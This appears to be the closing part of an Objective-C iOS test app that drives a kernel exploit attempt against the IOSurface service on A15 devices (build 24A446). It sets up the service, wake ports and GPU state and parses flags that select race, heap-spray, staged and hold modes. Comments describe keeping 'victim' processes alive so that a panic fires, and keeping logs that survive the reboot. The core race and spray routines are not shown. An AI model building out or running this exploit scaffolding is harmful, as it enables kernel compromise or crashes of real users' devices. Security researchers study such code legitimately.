    root.view.backgroundColor = [UIColor blackColor];
    UILabel *lab = [[UILabel alloc] initWithFrame:CGRectInset(UIScreen.mainScreen.bounds, 16, 60)];
    lab.text = @"IOSurface reclaim · A15 24A446";
    lab.textColor = [UIColor greenColor];
    lab.numberOfLines = 0;
    lab.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    [root.view addSubview:lab];
    self.window.rootViewController = root;
    [self.window makeKeyAndVisible];
}
@end

@interface AD : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@end

@implementation AD
- (BOOL)application:(UIApplication *)app didFinishLaunchingWithOptions:(NSDictionary *)o {
    (void)app; (void)o;
    gT0 = nowSec();
    NSString *dir = NSTemporaryDirectory();
    // per-role file: two processes of the same app must not interleave one file
    NSString *fn = [NSString stringWithFormat:@"reclaim.%s.%d.ndjson", gTag, (int)getpid()];
    gNd = fopen([[dir stringByAppendingPathComponent:fn] UTF8String], "a");
    // v5: a second, PERSISTENT copy. tmp/ does not survive the panic->recovery reboot, so a
    // panicking run used to lose its own trace; Documents/ survives and can be pulled after.
    NSString *pdir = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    if (pdir) gNdPersist = fopen([[pdir stringByAppendingPathComponent:fn] UTF8String], "a");
    ND([NSString stringWithFormat:
        @"{\"k\":\"@build\",\"ph\":\"note\",\"t\":0,\"id\":\"reclaim-a15-24a446\",\"src\":\"%s\","
         "\"d\":\"%s\",\"tm\":\"%s\",\"mode\":\"%s\",\"tag\":\"%s\",\"sweepSel\":%d,"
         "\"postKind\":\"%s\",\"sprayDur\":%.0f,\"wakeports\":%d,\"quietUs\":%d,\"stagedInflight\":%d}",
        ISRACE_BUILD_ID, __DATE__, __TIME__, gMode, gTag, gSweepSel, gPostKind, gSprayDur,
        gWakeN, gQuietUs, gStagedInflight]);

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            if (!strcmp(gMode, "probe")) { runProbe(gDur); exit(0); }

            loadIOSurface();
            if (findService() != 0) {
                note(@"no IOSurface service");
                ND(@"{\"k\":\"@abort\",\"ph\":\"note\",\"why\":\"no service\"}");
                exit(0);
            }
            // v5: allocate the async wake-port ring once and start draining replies. This must
            // happen before any callSelAsync.
            int wn = wakeInit(gWakeN);
            note(@"wakeports allocated=%d", wn);
            gWakeRun = 1;
            pthread_create(&gWakeTh, NULL, wakeDrainLoop, NULL);
            int gi = gpuInit(64, 8);
            note(@"gpuInit=%d", gi);
            if (gi != 0) { ND(@"{\"k\":\"@abort\",\"ph\":\"note\",\"why\":\"gpu init\"}"); exit(0); }
            note(@"surface id=%u", pGetID ? pGetID(gSurf) : 0);

            if (!strcmp(gMode, "race"))            runRace(kBudgetRace, 1);
            else if (!strcmp(gMode, "race-nostop"))runRace(kBudgetRace, 0);
            else if (!strcmp(gMode, "race-spray")) runRaceSpray(kBudgetRace, 0);
            else if (!strcmp(gMode, "staged"))     runStaged(gDur > 1 ? gDur : kBudgetRace);
            else if (!strcmp(gMode, "hold"))       runHold(gDur);
            else if (!strncmp(gMode, "spray", 5))  runSpray(gDur);
            else                                    runRace(kBudgetRace, 0);

            ND(@"{\"k\":\"@summary\",\"ph\":\"note\"}");
            usleep(200000);
            // Victim modes must NOT exit early: process death purges the notify node, and the
            // oracle panic lands ~31-34 s later from a system-wide broadcast. gExitAfter lets
            // the host end a stage deterministically instead of relying on terminate-existing.
            if (gExitAfter > 0) {
                note(@"staying alive until t=%.0f s", gExitAfter);
                while (nowSec() - gT0 < gExitAfter) sleep(1);
                note(@"exit-after reached");
                exit(0);
            }
            for (;;) sleep(1);
        }
    });
    return YES;
}
@end

int main(int argc, char *argv[]) {
    @autoreleasepool {
        for (int i = 1; i < argc; i++) {
            if      (!strcmp(argv[i], "--mode") && i + 1 < argc) { strncpy(gMode, argv[++i], sizeof(gMode) - 1); }
            else if (!strcmp(argv[i], "--tag")  && i + 1 < argc) { strncpy(gTag,  argv[++i], sizeof(gTag)  - 1); }
            else if (!strcmp(argv[i], "--dur")  && i + 1 < argc) { gDur     = atof(argv[++i]); }
            else if (!strcmp(argv[i], "--rate-us") && i + 1 < argc) { gRateUs = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--broadcast") && i + 1 < argc) { gBroadcast = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--sweep-selectors") && i + 1 < argc) { gSweepSel = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--batch") && i + 1 < argc) { gBatch = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--post-spray") && i + 1 < argc) { strncpy(gPostKind, argv[++i], sizeof(gPostKind) - 1); }
            else if (!strcmp(argv[i], "--spray-dur") && i + 1 < argc) { gSprayDur = atof(argv[++i]); }
            else if (!strcmp(argv[i], "--exit-after") && i + 1 < argc) { gExitAfter = atof(argv[++i]); }
            else if (!strcmp(argv[i], "--hold"))    { gHold = 1; }
            else if (!strcmp(argv[i], "--quiet-us") && i + 1 < argc) { gQuietUs = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--wakeports") && i + 1 < argc) { gWakeN = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--staged-inflight") && i + 1 < argc) { gStagedInflight = atoi(argv[++i]); }
            else if (!strcmp(argv[i], "--staged-gap") && i + 1 < argc) { gStagedGap = atof(argv[++i]); }
        }
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AD class]));
    }
}
